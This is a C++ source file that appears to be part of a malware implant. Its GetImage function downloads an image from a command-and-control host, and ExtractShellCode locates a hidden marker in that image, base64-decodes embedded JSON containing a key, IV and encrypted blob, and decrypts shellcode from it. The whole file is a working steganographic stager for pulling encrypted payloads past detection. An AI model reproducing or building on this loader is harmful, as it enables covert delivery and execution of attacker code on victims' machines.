#include "Steganography.h"
#include <windows.h>
#include <stdio.h>
#include "Utils/config.h"
#include "crt/Mystring.h"
#include "network/network.h"
#include "Utils/obfuscate.h"
#include "crypto/crypto.h"
#include "Utils/json.h"

ImageInfo GetImage(const wchar_t* C2_HOST, const INTERNET_PORT C2_PORT) {
    ImageInfo image;

    MyString response = HttpGet(C2_HOST, STAGE_PATH, C2_PORT, C2_SECURE);
    if (response.empty()) {
        return image;
    }

    for (usize i = 0; i < response.size(); ++i) {
        image.ImageBlob.push_back((BYTE)response[i]);
    }

    return image;
}

ImageInfo ExtractShellCode(const Vector<BYTE>& ImageBlob) {
    ImageInfo result;
    if (ImageBlob.empty()) {
        return result;
    }

    const char* MARKER = PAYLOAD_MARKER;
    const size_t markerLen = 11;
    size_t markerPos = 0;
    bool found = false;

    for (size_t i = 0; i + markerLen <= ImageBlob.size(); ++i) {
        bool match = true;
        for (size_t j = 0; j < markerLen; ++j) {
            if (ImageBlob[i + j] != (BYTE)MARKER[j]) {
                match = false;
                break;
            }
        }
        if (match) {
            markerPos = i + markerLen;
            found = true;
            break;
        }
    }

    if (!found) {
        return result;
    }

    while (markerPos < ImageBlob.size()) {
        char c = (char)ImageBlob[markerPos];
        if (c == '\r' || c == '\n' || c == ' ' || c == '\t') {
            markerPos++;
        } else {
            break;
        }
    }

    MyString b64_data;
    for (size_t i = markerPos; i < ImageBlob.size(); ++i) {
        char c = (char)ImageBlob[i];
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '+' || c == '/' || c == '=') {
            char tmp[2] = { c, 0 };
            b64_data.append(tmp);
        } else {
            break;
        }
    }

    if (b64_data.empty()) {
        return result;
    }

    Vector<BYTE> json_bytes = base64_decode(b64_data);
    if (json_bytes.empty()) {
        return result;
    }

    MyString json_str((const char*)&json_bytes[0], json_bytes.size());
    
    Json j = Json::parse(json_str);
    
    MyString key_b64  = j.value("key", "");
    MyString iv_b64   = j.value("iv", "");
    MyString blob_b64 = j.value("blob", "");

    if (key_b64.empty() || iv_b64.empty() || blob_b64.empty()) {
        return result;
    }

    result.shellcode = decryptShellCode(key_b64, iv_b64, blob_b64);
    
    return result;
}